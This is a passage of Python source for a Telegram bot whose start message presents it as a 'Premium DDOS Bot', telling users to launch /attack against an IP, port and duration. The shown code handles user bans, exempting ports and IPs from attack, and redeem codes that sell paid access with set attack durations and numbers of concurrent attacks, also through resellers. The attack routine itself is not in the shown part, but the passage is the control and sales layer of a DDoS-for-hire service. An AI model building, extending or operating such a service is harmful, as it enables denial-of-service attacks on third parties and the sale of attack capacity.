        f"✅ 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗖𝗼𝗺𝗽𝗹𝗲𝘁𝗲𝗱!\n\n📨 𝗦𝗲𝗻𝘁 𝘁𝗼: {success_count} 𝗰𝗵𝗮𝘁𝘀\n❌ 𝗙𝗮𝗶𝗹𝗲𝗱: {fail_count} 𝗰𝗵𝗮𝘁𝘀\n💬 𝗠𝗲𝘀𝘀𝗮𝗴𝗲: {message_text[:50]}..."
    )

# ================= BAN/UNBAN COMMANDS =================
async def ban_user_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝗯𝗮𝗻 𝘂𝘀𝗲𝗿𝘀!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /ban <user_id or @username>\n\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲𝘀:\n/ban 123456789\n/ban @username"
        )
        return

    target = context.args[0]
    target_user_id = None
    
    if target.startswith('@'):
        try:
            username = target[1:]
            target_user_id = f"username:{username}"
        except:
            await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘂𝘀𝗲𝗿𝗻𝗮𝗺𝗲 𝗳𝗼𝗿𝗺𝗮𝘁!")
            return
    else:
        try:
            target_user_id = int(target)
        except ValueError:
            await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘂𝘀𝗲𝗿 𝗜𝗗!")
            return
    
    if target_user_id == ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗖𝗮𝗻𝗻𝗼𝘁 𝗯𝗮𝗻 𝘁𝗵𝗲 𝗮𝗱𝗺𝗶𝗻!")
        return
    
    banned_users.add(target_user_id)
    banned_users_collection.update_one(
        {"user_id": target_user_id},
        {"$set": {"banned_at": get_current_time(), "banned_by": user_id}},
        upsert=True
    )
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id,
        text=f"✅ 𝗨𝘀𝗲𝗿 𝗕𝗮𝗻𝗻𝗲𝗱 𝗦𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!\n\n🚫 𝗨𝘀𝗲𝗿: `{target_user_id}`\n⛔ 𝗖𝗮𝗻𝗻𝗼𝘁 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁 𝗮𝗻𝘆𝗺𝗼𝗿𝗲.\n🔓 𝗨𝘀𝗲 /unban 𝘁𝗼 𝗿𝗲𝗺𝗼𝘃𝗲 𝗯𝗮𝗻.",
        parse_mode='Markdown'
    )
    
    if isinstance(target_user_id, int):
        try:
            await context.bot.send_message(
                chat_id=target_user_id,
                text="❌ 𝗬𝗼𝘂 𝗵𝗮𝘃𝗲 𝗯𝗲𝗲𝗻 𝗯𝗮𝗻𝗻𝗲𝗱 𝗳𝗿𝗼𝗺 𝘂𝘀𝗶𝗻𝗴 𝘁𝗵𝗶𝘀 𝗯𝗼𝘁!\n\n𝗬𝗼𝘂 𝗰𝗮𝗻𝗻𝗼𝘁 𝘂𝘀𝗲 𝗮𝗻𝘆 𝗰𝗼𝗺𝗺𝗮𝗻𝗱𝘀. 𝗖𝗼𝗻𝘁𝗮𝗰𝘁 𝗮𝗱𝗺𝗶𝗻 𝗳𝗼𝗿 𝗺𝗼𝗿𝗲 𝗶𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻."
            )
        except:
            pass

async def unban_user_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘂𝗻𝗯𝗮𝗻 𝘂𝘀𝗲𝗿𝘀!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /unban <user_id or @username>\n\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲𝘀:\n/unban 123456789\n/unban @username"
        )
        return

    target = context.args[0]
    target_user_id = None
    
    if target.startswith('@'):
        username = target[1:]
        target_user_id = f"username:{username}"
    else:
        try:
            target_user_id = int(target)
        except ValueError:
            await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘂𝘀𝗲𝗿 𝗜𝗗!")
            return
    
    if target_user_id not in banned_users:
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗨𝘀𝗲𝗿 `{target_user_id}` 𝗶𝘀 𝗻𝗼𝘁 𝗯𝗮𝗻𝗻𝗲𝗱!", parse_mode='Markdown')
        return
    
    banned_users.discard(target_user_id)
    banned_users_collection.delete_one({"user_id": target_user_id})
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id,
        text=f"✅ 𝗨𝘀𝗲𝗿 𝗨𝗻𝗯𝗮𝗻𝗻𝗲𝗱 𝗦𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!\n\n🔓 𝗨𝘀𝗲𝗿: `{target_user_id}`\n✅ 𝗖𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁 𝗮𝗴𝗮𝗶𝗻.",
        parse_mode='Markdown'
    )
    
    if isinstance(target_user_id, int):
        try:
            await context.bot.send_message(
                chat_id=target_user_id,
                text="✅ 𝗬𝗼𝘂 𝗵𝗮𝘃𝗲 𝗯𝗲𝗲𝗻 𝘂𝗻𝗯𝗮𝗻𝗻𝗲𝗱!\n\n𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁 𝗮𝗴𝗮𝗶𝗻. 𝗨𝘀𝗲 /start 𝘁𝗼 𝗯𝗲𝗴𝗶𝗻."
            )
        except:
            pass

async def banned_users_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘃𝗶𝗲𝘄 𝗯𝗮𝗻𝗻𝗲𝗱 𝘂𝘀𝗲𝗿𝘀!")
        return

    if not banned_users:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="📭 𝗡𝗼 𝗯𝗮𝗻𝗻𝗲𝗱 𝘂𝘀𝗲𝗿𝘀 𝗳𝗼𝘂𝗻𝗱")
        return

    message = "🚫 𝗕𝗮𝗻𝗻𝗲𝗱 𝗨𝘀𝗲𝗿𝘀:\n\n"
    for uid in banned_users:
        message += f"• `{uid}`\n"
    
    await context.bot.send_message(chat_id=update.effective_chat.id, text=message, parse_mode='Markdown')

# ================= BLOCK PORT =================
async def block_port_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝗯𝗹𝗼𝗰𝗸 𝗽𝗼𝗿𝘁𝘀!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /blockport <port>\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲: /blockport 1337")
        return

    try:
        port = int(context.args[0])
        
        if port < MIN_PORT or port > MAX_PORT:
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"❌ 𝗣𝗼𝗿𝘁 𝗺𝘂𝘀𝘁 𝗯𝗲 𝗯𝗲𝘁𝘄𝗲𝗲𝗻 {MIN_PORT} 𝗮𝗻𝗱 {MAX_PORT}!")
            return
        
        if port in BLOCKED_PORTS:
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗣𝗼𝗿𝘁 `{port}` 𝗶𝘀 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗯𝗹𝗼𝗰𝗸𝗲𝗱!", parse_mode='Markdown')
            return
        
        BLOCKED_PORTS.add(port)
        blocked_ports_collection.insert_one({"port": port})
        
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text=f"✅ 𝗣𝗼𝗿𝘁 `{port}` 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝘀𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!\n\n🚫 𝗡𝗼 𝗼𝗻𝗲 𝗰𝗮𝗻 𝗮𝘁𝘁𝗮𝗰𝗸 𝗼𝗻 𝗽𝗼𝗿𝘁 {port} 𝗻𝗼𝘄.",
            parse_mode='Markdown'
        )
    except ValueError:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗽𝗼𝗿𝘁 𝗻𝘂𝗺𝗯𝗲𝗿!")

async def unblock_port_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘂𝗻𝗯𝗹𝗼𝗰𝗸 𝗽𝗼𝗿𝘁𝘀!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /unblockport <port>\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲: /unblockport 1337")
        return

    try:
        port = int(context.args[0])
        
        if port not in BLOCKED_PORTS:
            await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗣𝗼𝗿𝘁 `{port}` 𝗶𝘀 𝗻𝗼𝘁 𝗯𝗹𝗼𝗰𝗸𝗲𝗱!", parse_mode='Markdown')
            return
        
        BLOCKED_PORTS.discard(port)
        blocked_ports_collection.delete_one({"port": port})
        
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text=f"✅ 𝗣𝗼𝗿𝘁 `{port}` 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝘂𝗻𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝘀𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!\n\n✅ 𝗡𝗼𝘄 𝘂𝘀𝗲𝗿𝘀 𝗰𝗮𝗻 𝗮𝘁𝘁𝗮𝗰𝗸 𝗼𝗻 𝗽𝗼𝗿𝘁 {port}.",
            parse_mode='Markdown'
        )
    except ValueError:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗽𝗼𝗿𝘁 𝗻𝘂𝗺𝗯𝗲𝗿!")

async def blocked_ports_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    
    can_use, reason = await can_use_bot(user_id, chat_id)
    if not can_use:
        return
    
    if not BLOCKED_PORTS:
        message = "✅ 𝗡𝗼 𝗽𝗼𝗿𝘁𝘀 𝗮𝗿𝗲 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 𝗯𝗹𝗼𝗰𝗸𝗲𝗱!"
    else:
        ports_list = ", ".join(f"`{p}`" for p in sorted(BLOCKED_PORTS))
        message = f"🚫 𝗕𝗹𝗼𝗰𝗸𝗲𝗱 𝗣𝗼𝗿𝘁𝘀:\n\n{ports_list}\n\n📊 𝗧𝗼𝘁𝗮𝗹: {len(BLOCKED_PORTS)} 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝗽𝗼𝗿𝘁𝘀"
    
    await context.bot.send_message(chat_id=chat_id, text=message, parse_mode='Markdown')

# ================= BLOCK IP =================
async def block_ip_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝗯𝗹𝗼𝗰𝗸 𝗜𝗣𝘀!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /blockip <ip>\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲: /blockip 192.168.1.1")
        return

    ip = context.args[0]
    
    ip_pattern = re.compile(r'^(\d{1,3}\.){3}\d{1,3}$')
    if not ip_pattern.match(ip):
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗜𝗣 𝗮𝗱𝗱𝗿𝗲𝘀𝘀 𝗳𝗼𝗿𝗺𝗮𝘁!\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲: 192.168.1.1")
        return
    
    if ip in BLOCKED_IPS:
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗜𝗣 `{ip}` 𝗶𝘀 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗯𝗹𝗼𝗰𝗸𝗲𝗱!", parse_mode='Markdown')
        return
    
    BLOCKED_IPS.add(ip)
    blocked_ips_collection.insert_one({"ip": ip})
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id, 
        text=f"✅ 𝗜𝗣 `{ip}` 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝘀𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!\n\n🚫 𝗡𝗼 𝗼𝗻𝗲 𝗰𝗮𝗻 𝗮𝘁𝘁𝗮𝗰𝗸 𝗼𝗻 {ip} 𝗻𝗼𝘄.",
        parse_mode='Markdown'
    )

async def unblock_ip_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘂𝗻𝗯𝗹𝗼𝗰𝗸 𝗜𝗣𝘀!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /unblockip <ip>\n𝗘𝘅𝗮𝗺𝗽𝗹𝗲: /unblockip 192.168.1.1")
        return

    ip = context.args[0]
    
    if ip not in BLOCKED_IPS:
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗜𝗣 `{ip}` 𝗶𝘀 𝗻𝗼𝘁 𝗯𝗹𝗼𝗰𝗸𝗲𝗱!", parse_mode='Markdown')
        return
    
    BLOCKED_IPS.discard(ip)
    blocked_ips_collection.delete_one({"ip": ip})
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id, 
        text=f"✅ 𝗜𝗣 `{ip}` 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝘂𝗻𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝘀𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!\n\n✅ 𝗡𝗼𝘄 𝘂𝘀𝗲𝗿𝘀 𝗰𝗮𝗻 𝗮𝘁𝘁𝗮𝗰𝗸 𝗼𝗻 {ip}.",
        parse_mode='Markdown'
    )

async def blocked_ips_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘃𝗶𝗲𝘄 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝗜𝗣𝘀!")
        return
    
    if not BLOCKED_IPS:
        message = "✅ 𝗡𝗼 𝗜𝗣𝘀 𝗮𝗿𝗲 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 𝗯𝗹𝗼𝗰𝗸𝗲𝗱!"
    else:
        ips_list = "\n".join(f"• `{ip}`" for ip in sorted(BLOCKED_IPS))
        message = f"🚫 𝗕𝗹𝗼𝗰𝗸𝗲𝗱 𝗜𝗣𝘀:\n\n{ips_list}\n\n📊 𝗧𝗼𝘁𝗮𝗹: {len(BLOCKED_IPS)} 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝗜𝗣𝘀"
    
    await context.bot.send_message(chat_id=chat_id, text=message, parse_mode='Markdown')

# ================= REDEEM CODE GENERATION =================
async def generate_redeem_code(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if not (user_id == ADMIN_USER_ID or is_reseller(user_id)):
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗻𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱!")
        return

    if len(context.args) < 2:
        await context.bot.send_message(
            chat_id=update.effective_chat.id, 
            text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /gen <name> <max_users> <time> [custom_code]\n\n"
                 "𝗘𝘅𝗮𝗺𝗽𝗹𝗲𝘀:\n"
                 "/gen PREMIUM 10 30d\n"
                 "/gen VIP 5 12h VIPCODE\n"
                 "/gen TEST 1 1d\n\n"
                 "📌 𝗧𝗶𝗺𝗲 𝗳𝗼𝗿𝗺𝗮𝘁𝘀: 30d, 12h, 45m, 60s"
        )
        return

    try:
        code_name = context.args[0]
        max_users = int(context.args[1])
        time_str = context.args[2]
        custom_code = context.args[3] if len(context.args) > 3 else None
        
        if max_users < 1 or max_users > 1000:
            await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗠𝗮𝘅 𝘂𝘀𝗲𝗿𝘀 𝗺𝘂𝘀𝘁 𝗯𝗲 𝗯𝗲𝘁𝘄𝗲𝗲𝗻 1 𝗮𝗻𝗱 1000!")
            return
        
        total_seconds = parse_time(time_str)
        if total_seconds <= 0:
            await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘁𝗶𝗺𝗲! 𝗨𝘀𝗲 30d, 12h, 45m, 60s")
            return
        
        formatted_time = format_time(total_seconds)
        
        if custom_code:
            redeem_code = custom_code.upper()
            existing = redeem_codes_collection.find_one({"code": redeem_code})
            if existing:
                await context.bot.send_message(chat_id=update.effective_chat.id, text=f"❌ 𝗖𝗼𝗱𝗲 `{redeem_code}` 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗲𝘅𝗶𝘀𝘁𝘀!", parse_mode='Markdown')
                return
        else:
            random_part = ''.join(random.choices(string.ascii_uppercase + string.digits, k=6))
            redeem_code = f"{code_name.upper()}_{random_part}"
        
        expiry_date = datetime.now(timezone.utc) + timedelta(seconds=total_seconds)
        
        redeem_codes_collection.insert_one({
            "code": redeem_code,
            "code_name": code_name,
            "expiry_date": expiry_date,
            "used_by": [],
            "max_uses": max_users,
            "redeem_count": 0,
            "time": formatted_time,
            "seconds": total_seconds,
            "created_by": user_id,
            "created_at": get_current_time()
        })
        
        keyboard = [[InlineKeyboardButton("📋 𝗖𝗹𝗶𝗰𝗸 𝘁𝗼 𝗰𝗼𝗽𝘆 𝗰𝗼𝗱𝗲", callback_data=f"copy_code_{redeem_code}")]]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        message = (
            f"✅ 𝗖𝗼𝗱𝗲 𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲𝗱 𝗦𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!\n\n"
            f"🏷️ 𝗡𝗮𝗺𝗲: `{code_name}`\n"
            f"🔑 𝗖𝗼𝗱𝗲: `{redeem_code}`\n"
            f"👥 𝗠𝗮𝘅 𝘂𝘀𝗲𝗿𝘀: {max_users}\n"
            f"⏰ 𝗩𝗮𝗹𝗶𝗱 𝗳𝗼𝗿: {formatted_time}\n"
            f"⚡ 𝗠𝗮𝘅 𝗱𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {PAID_USER_MAX_DURATION}s\n"
            f"⚡ 𝗖𝗼𝗻𝗰𝘂𝗿𝗿𝗲𝗻𝘁 𝗮𝘁𝘁𝗮𝗰𝗸𝘀: {PAID_USER_MAX_CONCURRENT}\n"
            f"📅 𝗘𝘅𝗽𝗶𝗿𝗲𝘀: {expiry_date.strftime('%Y-%m-%d %H:%M:%S')} UTC"
        )
        await context.bot.send_message(chat_id=update.effective_chat.id, text=message, parse_mode='Markdown', reply_markup=reply_markup)
        
    except ValueError as e:
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗻𝘂𝗺𝗯𝗲𝗿! 𝗘𝗿𝗿𝗼𝗿: {e}")
    except Exception as e:
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"❌ 𝗘𝗿𝗿𝗼𝗿: {e}")

async def copy_code_callback(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    code = query.data.replace("copy_code_", "")
    await query.edit_message_text(
        text=f"✅ 𝗖𝗼𝗱𝗲 𝗖𝗼𝗽𝗶𝗲𝗱!\n\n🔑 `{code}`\n\n𝗨𝘀𝗲 𝘁𝗵𝗶𝘀 𝗰𝗼𝗱𝗲 𝘄𝗶𝘁𝗵 /redeem",
        parse_mode='Markdown'
    )

async def redeem_code(update: Update, context: CallbackContext):
    chat_id = update.effective_chat.id
    user_id = update.effective_user.id

    if len(context.args) != 1:
        await context.bot.send_message(chat_id=chat_id, text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /redeem <code>")
        return

    code = context.args[0].upper()
    redeem_entry = redeem_codes_collection.find_one({"code": code})

    if not redeem_entry:
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗰𝗼𝗱𝗲!")
        return

    expiry_date = redeem_entry.get('expiry_date')
    if expiry_date and expiry_date.tzinfo is None:
        expiry_date = expiry_date.replace(tzinfo=timezone.utc)

    if expiry_date and expiry_date <= datetime.now(timezone.utc):
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗖𝗼𝗱𝗲 𝗲𝘅𝗽𝗶𝗿𝗲𝗱!")
        return

    max_uses = redeem_entry.get('max_uses', 1)
    redeem_count = redeem_entry.get('redeem_count', 0)
    
    if redeem_count >= max_uses:
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗖𝗼𝗱𝗲 𝗵𝗮𝘀 𝗿𝗲𝗮𝗰𝗵𝗲𝗱 𝗺𝗮𝘅𝗶𝗺𝘂𝗺 𝘂𝘀𝗲𝘀!")
        return

    if user_id in redeem_entry.get('used_by', []):
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗬𝗼𝘂 𝗵𝗮𝘃𝗲 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝘂𝘀𝗲𝗱 𝘁𝗵𝗶𝘀 𝗰𝗼𝗱𝗲!")
        return

    formatted_time = redeem_entry.get('time', '30d')
    seconds = redeem_entry.get('seconds', 30 * 86400)
    new_expiry = datetime.now(timezone.utc) + timedelta(seconds=seconds)

    users_collection.update_one(
        {"user_id": user_id},
        {"$set": {"expiry_date": new_expiry}},
        upsert=True
    )

    redeem_codes_collection.update_one(
        {"code": code},
        {"$inc": {"redeem_count": 1}, "$push": {"used_by": user_id}}
    )
    
    remaining_uses = max_uses - (redeem_count + 1)

    await context.bot.send_message(
        chat_id=chat_id, 
        text=f"✅ 𝗣𝗮𝗶𝗱 𝗔𝗰𝗰𝗲𝘀𝘀 𝗚𝗿𝗮𝗻𝘁𝗲𝗱!\n\n⏰ 𝗩𝗮𝗹𝗶𝗱 𝗳𝗼𝗿: {formatted_time}\n⚡ 𝗠𝗮𝘅 𝗱𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {PAID_USER_MAX_DURATION}s\n⚡ 𝗖𝗮𝗻 𝗿𝘂𝗻: {PAID_USER_MAX_CONCURRENT} 𝗮𝘁𝘁𝗮𝗰𝗸𝘀 𝗮𝘁 𝗼𝗻𝗰𝗲\n👥 𝗥𝗲𝗺𝗮𝗶𝗻𝗶𝗻𝗴 𝘂𝘀𝗲𝘀: {remaining_uses}"
    )

# ================= COMMANDS =================

async def start(update: Update, context: CallbackContext):
    chat_id = update.effective_chat.id
    user_id = update.effective_user.id
    chat_type = update.effective_chat.type
    chat_title = update.effective_chat.title if update.effective_chat.title else None
    
    await save_chat(chat_id, chat_type, chat_title)
    
    if is_user_banned(user_id):
        await context.bot.send_message(
            chat_id=chat_id,
            text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗯𝗮𝗻𝗻𝗲𝗱 𝗳𝗿𝗼𝗺 𝘂𝘀𝗶𝗻𝗴 𝘁𝗵𝗶𝘀 𝗯𝗼𝘁!\n\n𝗬𝗼𝘂 𝗰𝗮𝗻𝗻𝗼𝘁 𝘂𝘀𝗲 𝗮𝗻𝘆 𝗰𝗼𝗺𝗺𝗮𝗻𝗱𝘀. 𝗖𝗼𝗻𝘁𝗮𝗰𝘁 𝗮𝗱𝗺𝗶𝗻 𝗳𝗼𝗿 𝗺𝗼𝗿𝗲 𝗶𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻."
        )
        return
    
    if is_maintenance_mode() and user_id != ADMIN_USER_ID:
        await context.bot.send_message(
            chat_id=chat_id,
            text="🔧 𝗠𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲 𝗠𝗼𝗱𝗲 𝗶𝘀 𝗮𝗰𝘁𝗶𝘃𝗲!\n\n𝗧𝗵𝗲 𝗯𝗼𝘁 𝗶𝘀 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 𝘂𝗻𝗱𝗲𝗿 𝗺𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲. 𝗣𝗹𝗲𝗮𝘀𝗲 𝘁𝗿𝘆 𝗮𝗴𝗮𝗶𝗻 𝗹𝗮𝘁𝗲𝗿.\n\n𝗧𝗵𝗮𝗻𝗸 𝘆𝗼𝘂 𝗳𝗼𝗿 𝘆𝗼𝘂𝗿 𝗽𝗮𝘁𝗶𝗲𝗻𝗰𝗲! 🔧"
        )
        return
    
    can_use, reason = await can_use_bot(user_id, chat_id)
    if not can_use:
        if reason == "group_not_approved":
            await context.bot.send_message(chat_id=chat_id, text="❌ 𝗧𝗵𝗶𝘀 𝗴𝗿𝗼𝘂𝗽 𝗶𝘀 𝗻𝗼𝘁 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱 𝘆𝗲𝘁!\n𝗖𝗼𝗻𝘁𝗮𝗰𝘁 @TEAMHARSH09𝗳𝗼𝗿 𝗮𝗽𝗽𝗿𝗼𝘃𝗮𝗹.")
        elif reason == "private_not_allowed":
            await context.bot.send_message(
                chat_id=chat_id, 
                text="❌ 𝗣𝗿𝗶𝘃𝗮𝘁𝗲 𝗰𝗵𝗮𝘁 𝗶𝘀 𝗻𝗼𝘁 𝗮𝗹𝗹𝗼𝘄𝗲𝗱!\n𝗨𝘀𝗲 /redeem 𝘁𝗼 𝗮𝗰𝘁𝗶𝘃𝗮𝘁𝗲 𝗽𝗮𝗶𝗱 𝗮𝗰𝗰𝗲𝘀𝘀 𝗼𝗿 𝘂𝘀𝗲 𝗶𝗻 𝗮𝗽𝗽𝗿𝗼𝘃𝗲𝗱 𝗴𝗿𝗼𝘂𝗽."
            )
        return
    
    message = (
        f"🔥 𝗪𝗲𝗹𝗰𝗼𝗺𝗲 𝘁𝗼 @TEAMHARSH09𝗣𝗼𝘄𝗲𝗿 🔥\n\n"
        f"𝗣𝗿𝗲𝗺𝗶𝘂𝗺 𝗗𝗗𝗢𝗦 𝗕𝗼𝘁\n"
        f"𝗢𝗽𝗲𝗿𝗮𝘁𝗼𝗿: @TEAMHARSH09\n\n"
        f"𝗨𝘀𝗲 /attack <IP> <PORT> <DURATION>\n"
        f"⚡ 𝗠𝗮𝘅 𝗱𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {PAID_USER_MAX_DURATION}s\n"
        f"{get_user_active_count_text(user_id, chat_id)}\n"
        f"𝗚𝗲𝘁 𝘀𝘁𝗮𝗿𝘁𝗲𝗱! ⚔️💥"
    )
    await context.bot.send_message(chat_id=chat_id, text=message)

async def help_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    
    if is_user_banned(user_id):
        await context.bot.send_message(chat_id=chat_id, text="❌ 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗯𝗮𝗻𝗻𝗲𝗱 𝗳𝗿𝗼𝗺 𝘂𝘀𝗶𝗻𝗴 𝘁𝗵𝗶𝘀 𝗯𝗼𝘁!")
        return
    
    if is_maintenance_mode() and user_id != ADMIN_USER_ID:
